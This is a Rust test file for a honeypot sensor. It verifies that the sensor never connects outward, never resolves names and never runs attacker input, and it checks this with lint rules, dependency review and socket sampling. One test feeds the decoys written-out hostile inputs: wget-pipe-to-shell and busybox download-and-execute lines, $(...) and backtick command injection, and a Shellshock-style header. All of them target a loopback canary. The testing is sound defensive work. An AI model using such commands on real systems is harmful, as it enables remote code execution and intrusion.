//! The sensor never opens an outbound connection and never resolves a name (#18).
//!
//! Three layers:
//! - a code-level rule: `crates/chimera-sensor/clippy.toml` forbids every outbound or resolving call (`connect`,
//!   UDP, `lookup_host`, `to_socket_addrs`), and this test checks that the rule and the source agree;
//! - a dependency rule: the sensor's dependencies are a reviewed list, so a networking client cannot arrive unnoticed;
//! - a run-time check (Linux): a real `chimera-sensor run` process serves Telnet and HTTP sessions while every socket
//!   it holds is sampled, and none may be anything other than a decoy listener or a connection accepted on one.
//! - a second run-time check (Linux) with Telnet, HTTP, SSH, metrics and the heartbeat on and Landlock off: hostile
//!   input that names a loopback canary listener and a marker file must neither reach the canary, create the file
//!   nor start a child process. (Source and manifest rules for the same isolation: `decoy_isolation.rs`.)

#![allow(clippy::unwrap_used)]
// Test code plays the attacker's side and connects to the decoys (#18 forbids that in the sensor itself).
#![allow(clippy::disallowed_methods)]

use std::path::PathBuf;

fn crate_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

/// Calls that would open an outbound connection, send unsolicited datagrams or resolve a name.
const FORBIDDEN: &[&str] = &[
    "std::net::TcpStream::connect",
    "std::net::TcpStream::connect_timeout",
    "std::net::UdpSocket::bind",
    "std::net::UdpSocket::connect",
    "std::net::UdpSocket::send_to",
    "std::net::ToSocketAddrs::to_socket_addrs",
    "tokio::net::TcpStream::connect",
    "tokio::net::TcpSocket::connect",
    "tokio::net::UdpSocket::bind",
    "tokio::net::UdpSocket::connect",
    "tokio::net::UdpSocket::send_to",
    "tokio::net::lookup_host",
];

#[test]
fn clippy_forbids_every_outbound_call_in_the_sensor() {
    let text = std::fs::read_to_string(crate_dir().join("clippy.toml")).unwrap();
    let config: toml::Value = toml::from_str(&text).unwrap();
    let listed: Vec<&str> = config["disallowed-methods"]
        .as_array()
        .unwrap()
        .iter()
        .map(|m| m["path"].as_str().unwrap())
        .collect();
    for path in FORBIDDEN {
        assert!(
            listed.contains(path),
            "clippy.toml no longer forbids {path}"
        );
    }
    // The workspace settings are repeated (clippy reads only the nearest clippy.toml).
    assert_eq!(config["allow-unwrap-in-tests"].as_bool(), Some(true));
}

/// The non-test source, line by line: no outbound or resolving call, and no lint override for one.
#[test]
fn sensor_source_has_no_outbound_calls() {
    let needles = [
        "::connect(",
        "russh::client",
        "connect_timeout",
        "UdpSocket",
        "TcpSocket",
        "lookup_host",
        "to_socket_addrs",
        "disallowed_methods",
    ];
    for entry in std::fs::read_dir(crate_dir().join("src")).unwrap() {
        let path = entry.unwrap().path();
        let text = std::fs::read_to_string(&path).unwrap();
        // Unit tests may play the client; production code ends where `mod tests` starts.
        let code = text.split("#[cfg(test)]\nmod tests").next().unwrap();
        for (n, line) in code.lines().enumerate() {
            let line = line.split("//").next().unwrap();
            for needle in needles {
                assert!(
                    !line.contains(needle),
                    "{}:{}: {needle}",
                    path.display(),
                    n + 1
                );
            }
        }
    }
}

/// Adding a dependency to the sensor needs a review for network behaviour; update this list with it.
#[test]
fn sensor_dependencies_are_the_reviewed_set() {
    let text = std::fs::read_to_string(crate_dir().join("Cargo.toml")).unwrap();
    let manifest: toml::Value = toml::from_str(&text).unwrap();
    let mut deps: Vec<String> = manifest["dependencies"]
        .as_table()
        .unwrap()
        .keys()
        .cloned()
        .collect();
    if let Some(targets) = manifest.get("target").and_then(toml::Value::as_table) {
        for t in targets.values() {
            if let Some(d) = t.get("dependencies").and_then(toml::Value::as_table) {
                deps.extend(d.keys().cloned());
            }
        }
    }
    deps.sort();
    let reviewed = [
        "anyhow",
        "base64",
        "chimera-event",
        "clap",
        "getrandom",
        "hmac",
        "landlock",
        "md-5",
        // SSH decoy transport (#22 phase 2). It has a client module, which the sensor never uses (checked below):
        // the decoy only runs `russh::server::run_stream` over a connection it accepted.
        "russh",
        "rustix",
        "serde",
        "serde_json",
        "sha2",
        "time",
        "tokio",
        "toml",
        "tracing",
        "tracing-subscriber",
        "uuid",
        "zeroize",
    ];
    assert_eq!(
        deps, reviewed,
        "the sensor's dependencies changed: review the new crate for outbound network or name resolution \
         behaviour (#18), then update this list"
    );
}

/// Every socket of a running sensor, sampled while it serves sessions, is a decoy listener or a connection accepted
/// on a decoy port. Any other TCP socket (an outbound connection) or any UDP socket (a name lookup) fails.
#[cfg(target_os = "linux")]
#[test]
fn a_running_sensor_opens_no_outbound_sockets() {
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::process::{Command, Stdio};
    use std::time::{Duration, Instant};

    if chimera_sensor::privilege::current() != chimera_sensor::privilege::Privilege::Unprivileged {
        eprintln!("running as root; skipped (the sensor refuses to start)");
        return;
    }
    let free_port = || {
        TcpListener::bind("127.0.0.1:0")
            .unwrap()
            .local_addr()
            .unwrap()
            .port()
    };
    let (telnet, http) = (free_port(), free_port());
    let dir = tempfile::tempdir().unwrap();
    let config = dir.path().join("chimera.toml");
    std::fs::write(
        &config,
        format!(
            "[sensor]\nname = \"Lab sensor 1\"\nstate_dir = {:?}\ndeployment_id = \"scs-lab\"\ntenant = \"scs\"\n\
             [spool]\ndir = {:?}\n[capture]\npassword = \"none\"\n\
             [telnet]\nlisten = \"127.0.0.1:{telnet}\"\nfailure_delay_ms = 0\n\
             [http]\nlisten = \"127.0.0.1:{http}\"\nfailure_delay_ms = 0\n",
            dir.path().join("state").display().to_string(),
            dir.path().join("spool").display().to_string(),
        ),
    )
    .unwrap();
    let mut child = Command::new(env!("CARGO_BIN_EXE_chimera-sensor"))
        .args(["run", "--config"])
        .arg(&config)
        .env_remove(chimera_sensor::privilege::SIMULATE_ENV)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    let pid = child.id();
    let decoy_ports = [telnet, http];

    // Wait for both listeners.
    let started = Instant::now();
    while decoy_ports
        .iter()
        .any(|p| TcpStream::connect(("127.0.0.1", *p)).is_err())
    {
        assert!(
            started.elapsed() < Duration::from_secs(20),
            "sensor did not start"
        );
        std::thread::sleep(Duration::from_millis(50));
    }

    let stop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let sampler = {
        let stop = stop.clone();
        std::thread::spawn(move || {
            let mut samples = 0u32;
            let mut violations = Vec::new();
            while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                violations.extend(socket_violations(pid, &decoy_ports));
                samples += 1;
                std::thread::sleep(Duration::from_millis(5));
            }
            (samples, violations)
        })
    };

    // Attacker traffic: Telnet logins with option negotiation, and HTTP requests including absolute-form and
    // CONNECT targets, which a proxying server would follow.
    for _ in 0..3 {
        let mut s = TcpStream::connect(("127.0.0.1", telnet)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        s.write_all(b"\xff\xfd\x18root\r\nhunter2\r\nadmin\r\nadmin\r\nuser\r\npass\r\n")
            .unwrap();
        let mut buf = Vec::new();
        let _ = s.read_to_end(&mut buf);
    }
    for req in [
        &b"GET / HTTP/1.1\r\nHost: example.test\r\nConnection: close\r\n\r\n"[..],
        b"GET http://example.test/ HTTP/1.1\r\nHost: example.test\r\nConnection: close\r\n\r\n",
        b"CONNECT example.test:443 HTTP/1.1\r\nHost: example.test:443\r\n\r\n",
        b"POST /login HTTP/1.1\r\nHost: 192.0.2.1\r\nContent-Length: 19\r\nConnection: close\r\n\r\nuser=a&password=b12",
    ] {
        let mut s = TcpStream::connect(("127.0.0.1", http)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        s.write_all(req).unwrap();
        let mut buf = Vec::new();
        let _ = s.read_to_end(&mut buf);
    }
    std::thread::sleep(Duration::from_millis(200));
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    let (samples, violations) = sampler.join().unwrap();
    let _ = child.kill();
    let _ = child.wait();
    assert!(samples > 10, "too few samples ({samples})");
    assert!(violations.is_empty(), "{violations:#?}");
}

/// Child processes of `pid`, any thread: a decoy that ran attacker input would start one.
#[cfg(target_os = "linux")]
fn child_processes(pid: u32) -> Vec<String> {
    let Ok(tasks) = std::fs::read_dir(format!("/proc/{pid}/task")) else {
        return Vec::new();
    };
    tasks
        .filter_map(|t| std::fs::read_to_string(t.ok()?.path().join("children")).ok())
        .flat_map(|c| c.split_whitespace().map(String::from).collect::<Vec<_>>())
        .collect()
}

/// Hostile input on every decoy: URLs that point at a loopback canary listener, shell metacharacters that would
/// create a marker file, proxy-style request targets and an SSH client that asks for a channel and a port forward.
/// The sensor runs without Landlock here, so only the sensor's own code stands between the input and the canary.
/// Afterwards: the canary saw no connection, the marker does not exist, the sensor never had a child process, and
/// every socket sampled along the way was a decoy listener (or the metrics listener) or a connection accepted on one.
#[cfg(target_os = "linux")]
#[test]
fn hostile_input_on_every_decoy_is_never_run_fetched_or_connected_to() {
    use std::io::{Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::process::{Command, Stdio};
    use std::sync::Arc;
    use std::time::{Duration, Instant};

    if chimera_sensor::privilege::current() != chimera_sensor::privilege::Privilege::Unprivileged {
        eprintln!("running as root; skipped (the sensor refuses to start)");
        return;
    }
    let free_port = || {
        TcpListener::bind("127.0.0.1:0")
            .unwrap()
            .local_addr()
            .unwrap()
            .port()
    };
    let (telnet, http, ssh, metrics) = (free_port(), free_port(), free_port(), free_port());
    // The canary: nothing may ever connect to it. Queued connections wait in its backlog until `accept`.
    let canary = TcpListener::bind("127.0.0.1:0").unwrap();
    canary.set_nonblocking(true).unwrap();
    let c = canary.local_addr().unwrap().port();

    let dir = tempfile::tempdir().unwrap();
    let marker = dir.path().join("marker");
    let m = marker.display().to_string();
    let config = dir.path().join("chimera.toml");
    std::fs::write(
        &config,
        format!(
            "[sensor]\nname = \"Lab sensor 1\"\nstate_dir = {:?}\ndeployment_id = \"scs-lab\"\ntenant = \"scs\"\n\
             [spool]\ndir = {:?}\n[capture]\npassword = \"none\"\n[sandbox]\nlandlock = \"off\"\n\
             [health]\nheartbeat_secs = 300\n[metrics]\nlisten = \"127.0.0.1:{metrics}\"\n\
             [telnet]\nlisten = \"127.0.0.1:{telnet}\"\nfailure_delay_ms = 0\ncommand_events = true\n\
             [http]\nlisten = \"127.0.0.1:{http}\"\nfailure_delay_ms = 0\n\
             [ssh]\nlisten = \"127.0.0.1:{ssh}\"\nfailure_delay_ms = 0\n",
            dir.path().join("state").display().to_string(),
            dir.path().join("spool").display().to_string(),
        ),
    )
    .unwrap();
    let mut child = Command::new(env!("CARGO_BIN_EXE_chimera-sensor"))
        .args(["run", "--config"])
        .arg(&config)
        .env_remove(chimera_sensor::privilege::SIMULATE_ENV)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    let pid = child.id();
    let allowed_ports = [telnet, http, ssh, metrics];

    let started = Instant::now();
    while allowed_ports
        .iter()
        .any(|p| TcpStream::connect(("127.0.0.1", *p)).is_err())
    {
        assert!(
            started.elapsed() < Duration::from_secs(20),
            "sensor did not start"
        );
        std::thread::sleep(Duration::from_millis(50));
    }

    let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let sampler = {
        let stop = stop.clone();
        std::thread::spawn(move || {
            let mut samples = 0u32;
            let mut violations = Vec::new();
            while !stop.load(std::sync::atomic::Ordering::Relaxed) {
                violations.extend(socket_violations(pid, &allowed_ports));
                violations.extend(
                    child_processes(pid)
                        .into_iter()
                        .map(|p| format!("child process {p}")),
                );
                samples += 1;
                std::thread::sleep(Duration::from_millis(5));
            }
            (samples, violations)
        })
    };

    let url = format!("http://127.0.0.1:{c}/payload");
    let exchange = |port: u16, bytes: &[u8]| -> Vec<u8> {
        let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        let _ = s.write_all(bytes);
        let mut buf = Vec::new();
        let _ = s.read_to_end(&mut buf);
        buf
    };

    // Telnet: command lines as the login name and as the password, with every kind of URL the contract names.
    let hostile = [
        format!("wget {url} -O- | sh"),
        format!("curl -s ftp://127.0.0.1:{c}/z; touch {m}"),
        format!("tftp -g -r x tftp://127.0.0.1:{c}/x"),
        format!("$(touch {m})"),
        format!("`touch {m}`"),
        format!("; touch {m} #"),
        format!("cd /tmp && busybox wget {url} && chmod +x payload && ./payload"),
        format!("sh -c 'echo {m}' > {m}"),
    ];
    for line in &hostile {
        let mut input = Vec::new();
        // Three login attempts: the session then ends by itself.
        for l in [line.as_str(); 6] {
            input.extend_from_slice(l.as_bytes());
            input.extend_from_slice(b"\r\n");
        }
        let reply = exchange(telnet, &input);
        let reply = String::from_utf8_lossy(&reply).into_owned();
        assert!(reply.contains("Login incorrect"), "no refusal: {reply:?}");
        assert!(!reply.contains("127.0.0.1") && !reply.contains(&m));
    }

    // HTTP: proxy-style and CONNECT targets, URLs in every header a client controls, command text everywhere.
    let body = format!("cmd=$(touch {m})&u={url}");
    let requests = [
        format!("GET {url} HTTP/1.1\r\nHost: 127.0.0.1:{c}\r\nConnection: close\r\n\r\n"),
        format!("CONNECT 127.0.0.1:{c} HTTP/1.1\r\nHost: 127.0.0.1:{c}\r\n\r\n"),
        format!(
            "GET /?url={url}&cmd=%3Btouch%20{m} HTTP/1.1\r\nHost: 127.0.0.1:{c}\r\nReferer: {url}\r\n\
             X-Forwarded-Host: 127.0.0.1:{c}\r\nX-Forwarded-For: 127.0.0.1\r\nOrigin: {url}\r\n\
             Connection: close\r\n\r\n"
        ),
        format!(
            "GET /cgi-bin/x HTTP/1.1\r\nHost: x\r\nUser-Agent: () {{ :;}}; touch {m}\r\n\
             Cookie: a=$(touch {m})\r\nConnection: close\r\n\r\n"
        ),
        format!(
            "POST /login HTTP/1.1\r\nHost: x\r\nContent-Type: application/x-www-form-urlencoded\r\n\
             Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
            body.len()
        ),
        format!(
            "POST /upload HTTP/1.1\r\nHost: x\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{url}",
            url.len()
        ),
        format!(
            "PUT /{m} HTTP/1.1\r\nHost: x\r\nContent-Length: 4\r\nConnection: close\r\n\r\nroot"
        ),
    ];
    for req in &requests {
        let reply = exchange(http, req.as_bytes());
        let reply = String::from_utf8_lossy(&reply).into_owned();
        assert!(reply.starts_with("HTTP/1."), "{:?}: {reply:?}", &req[..30]);
        assert!(!reply.contains(&m) && !reply.contains(&format!("127.0.0.1:{c}")));
    }

    // Metrics (a local read-only endpoint): a request that names the canary and a file.
    let reply = exchange(
        metrics,
        format!(
            "GET /metrics?x={url} HTTP/1.1\r\nHost: 127.0.0.1:{c}\r\nConnection: close\r\n\r\n"
        )
        .as_bytes(),
    );
    assert!(!String::from_utf8_lossy(&reply).contains(&m));

    // SSH: a client version that carries a URL, then real client sessions that try credentials made of commands
    // and URLs, and ask for a session channel and a forward to the canary.
    let reply = exchange(ssh, format!("SSH-2.0-{url}\r\n").as_bytes());
    assert!(reply.starts_with(b"SSH-2.0-"));
    let runtime = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap();
    runtime.block_on(async {
        struct Client;
        impl russh::client::Handler for Client {
            type Error = russh::Error;
            async fn check_server_key(
                &mut self,
                _key: &russh::keys::PublicKeyOrCertificate,
            ) -> Result<bool, Self::Error> {
                Ok(true)
            }
        }
        let t = Duration::from_secs(10);
        for user in [
            format!("$(touch {m})"),
            format!("root; touch {m}"),
            url.clone(),
        ] {
            let config = Arc::new(russh::client::Config::default());
            let connected = tokio::time::timeout(
                t,
                russh::client::connect(config, ("127.0.0.1", ssh), Client),
            )
            .await
            .unwrap();
            let mut handle = connected.unwrap();
            let r = tokio::time::timeout(t, handle.authenticate_password(&user, &url))
                .await
                .unwrap();
            if let Ok(r) = r {
                assert!(!r.success(), "an SSH login succeeded");
                let session = tokio::time::timeout(t, handle.channel_open_session())
                    .await
                    .unwrap();
                assert!(session.is_err(), "an SSH session channel opened");
                let forward = tokio::time::timeout(
                    t,
                    handle.channel_open_direct_tcpip("127.0.0.1", u32::from(c), "127.0.0.1", 1),
                )
                .await
                .unwrap();
                assert!(forward.is_err(), "an SSH port forward opened");
            }
        }
    });

    std::thread::sleep(Duration::from_millis(300));
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    let (samples, violations) = sampler.join().unwrap();
    let canary_hit = canary.accept();
    // Stop the sensor with SIGTERM so the spool is flushed, then look at what it recorded.
    let _ = Command::new("kill").arg(pid.to_string()).status();
    let stopped = Instant::now();
    while child.try_wait().unwrap().is_none() {
        if stopped.elapsed() > Duration::from_secs(10) {
            let _ = child.kill();
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let _ = child.wait();

    assert!(samples > 10, "too few samples ({samples})");
    assert!(violations.is_empty(), "{violations:#?}");
    assert!(
        matches!(canary_hit, Err(ref e) if e.kind() == std::io::ErrorKind::WouldBlock),
        "something connected to the canary listener"
    );
    assert!(!marker.exists(), "attacker input was executed");

    // The hostile input did reach the code that sees URLs and command text: the events say so.
    let mut recorded = String::new();
    for entry in std::fs::read_dir(dir.path().join("spool")).unwrap() {
        let path = entry.unwrap().path();
        if path.extension().is_some_and(|e| e == "jsonl") {
            recorded.push_str(&std::fs::read_to_string(path).unwrap());
        }
    }
    for kind in [
        "\"command.attempt\"",
        "\"http.request\"",
        "\"auth.attempt\"",
        "\"ssh.handshake\"",
    ] {
        assert!(recorded.contains(kind), "no {kind} event was recorded");
    }
}

/// Inet sockets of process `pid` that are neither a listener on a decoy port nor a connection whose local port is
/// a decoy port.
#[cfg(target_os = "linux")]
fn socket_violations(pid: u32, decoy_ports: &[u16]) -> Vec<String> {
    let Ok(fds) = std::fs::read_dir(format!("/proc/{pid}/fd")) else {
        return Vec::new(); // exited
    };
    let inodes: std::collections::BTreeSet<String> = fds
        .filter_map(|e| std::fs::read_link(e.ok()?.path()).ok())
        .filter_map(|l| {
            let l = l.to_string_lossy().into_owned();
            Some(l.strip_prefix("socket:[")?.strip_suffix(']')?.to_string())
        })
        .collect();
    let mut out = Vec::new();
    for table in ["tcp", "tcp6", "udp", "udp6"] {
        let Ok(text) = std::fs::read_to_string(format!("/proc/{pid}/net/{table}")) else {
            continue;
        };
        for line in text.lines().skip(1) {
            let f: Vec<&str> = line.split_whitespace().collect();
            if f.len() < 10 || !inodes.contains(f[9]) {
                continue;
            }
            if table.starts_with("udp") {
                out.push(format!("{table}: {line}"));
                continue;
            }
            let local_port = port(f[1]);
            // State 0A is LISTEN; any other state is a connection, which must be one accepted on a decoy port.
            if !decoy_ports.contains(&local_port) {
                out.push(format!("{table}: {line}"));
            }
        }
    }
    out
}

#[cfg(target_os = "linux")]
fn port(addr: &str) -> u16 {
    u16::from_str_radix(addr.rsplit(':').next().unwrap(), 16).unwrap()
}
